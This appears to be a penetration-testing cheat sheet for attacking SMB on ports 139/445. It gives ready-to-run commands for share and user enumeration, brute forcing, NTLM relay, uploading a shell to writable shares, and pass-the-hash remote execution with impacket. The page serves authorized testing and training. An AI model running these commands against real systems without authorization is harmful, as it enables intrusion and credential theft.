# 🗃️ Port 139/445 — SMB is Open

> SMB (Server Message Block) — file sharing. One of the most fruitful services to enumerate.

---

## Step 1: Nmap Scripts
```bash
nmap -sC -sV -p139,445 <TARGET>
nmap --script smb-enum-shares,smb-enum-users,smb-os-discovery,smb-protocols,smb-security-mode -p445 <TARGET>
nmap --script smb-vuln* -p445 <TARGET>
```

## Step 2: Null Session Enumeration
```bash
# List shares with no creds
smbclient -N -L //<TARGET>
netexec smb <TARGET> -u '' -p '' --shares
netexec smb <TARGET> -u 'guest' -p '' --shares

# Enumerate users
netexec smb <TARGET> -u '' -p '' --users
netexec smb <TARGET> -u '' -p '' --rid-brute
netexec smb <TARGET> -u 'guest' -p '' --rid-brute

# Full enum4linux
enum4linux -a <TARGET>

# rpcclient
rpcclient -U '' -N <TARGET>
> enumdomusers
> enumdomgroups
> querydominfo
```

## Step 3: Connect to Shares
```bash
# Interactive connection
smbclient //<TARGET>/<SHARE> -U '<USER>%<PASS>'
smbclient //<TARGET>/<SHARE> -N  # null session

# Inside smbclient:
ls
cd <directory>
get <file>
mget *
put <file>     # if writable
```

## Step 4: Download Everything
```bash
# Recursively download a share
smbget -R smb://<TARGET>/<SHARE> -U '<USER>%<PASS>'

# Or mount it
mount -t cifs //<TARGET>/<SHARE> /mnt/smb -o username=<USER>,password=<PASS>
```

## Step 5: Authenticated Enumeration
```bash
netexec smb <TARGET> -u '<USER>' -p '<PASS>' --shares
netexec smb <TARGET> -u '<USER>' -p '<PASS>' --users
netexec smb <TARGET> -u '<USER>' -p '<PASS>' --groups
netexec smb <TARGET> -u '<USER>' -p '<PASS>' --sessions
netexec smb <TARGET> -u '<USER>' -p '<PASS>' --loggedon-users
```

## Step 6: Check for Vulnerabilities
| Vulnerability | Check |
|---------------|-------|
| EternalBlue (MS17-010) | `nmap --script smb-vuln-ms17-010 -p445 <TARGET>` |
| SMB Signing Disabled | `netexec smb <TARGET> --gen-relay-list targets.txt` → NTLM relay |
| Writable shares | Upload a shell if web root is shared |
| Password in files | `grep -ri 'password' /mnt/smb/` |

## Step 7: Brute Force
```bash
netexec smb <TARGET> -u users.txt -p passwords.txt
netexec smb <TARGET> -u users.txt -p passwords.txt --continue-on-success
hydra -L users.txt -P passwords.txt smb://<TARGET>
```

## Step 8: Pass-the-Hash (if you have NTLM hash)
```bash
netexec smb <TARGET> -u '<USER>' -H '<NTLM_HASH>' --shares
impacket-psexec <DOMAIN>/<USER>@<TARGET> -hashes :<NTLM_HASH>
impacket-smbexec <DOMAIN>/<USER>@<TARGET> -hashes :<NTLM_HASH>
```

> 📖 **Detailed notes:** [[SMB|Pentest-Notes-Protocols-And-Services-Ports-139-445-Smb]] · [[NetBIOS|Pentest-Notes-Protocols-And-Services-Ports-137-Or-138-Or-139-Or-Netbios]] · [[Impacket|Pentest-Notes-Active-Directory-Pentesting-Tools-Impacket]]
